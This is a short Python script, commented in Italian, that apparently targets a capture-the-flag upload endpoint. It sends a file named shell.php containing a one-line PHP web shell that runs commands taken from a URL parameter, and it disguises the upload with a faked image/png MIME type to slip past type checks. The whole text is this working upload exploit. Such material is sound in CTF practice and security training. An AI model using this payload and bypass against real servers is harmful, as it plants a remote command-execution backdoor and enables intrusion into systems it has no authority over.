import requests

url = "http://target.ctf/upload"

# Formato della tupla: 'nome_campo_form': ('nome_file', 'contenuto_file', 'mime_type_falsificato')
files = {
    # File creato in memoria con MIME type camuffato da immagine PNG
    'avatar': ('shell.php', '<?php system($_GET["cmd"]); ?>', 'image/png')
}

# Posso anche inviare dati form normali insieme al file
extra_data = {
    "user": "cyber_hacker",
    "submit": "Upload"
}

response = requests.post(url, files=files, data=extra_data)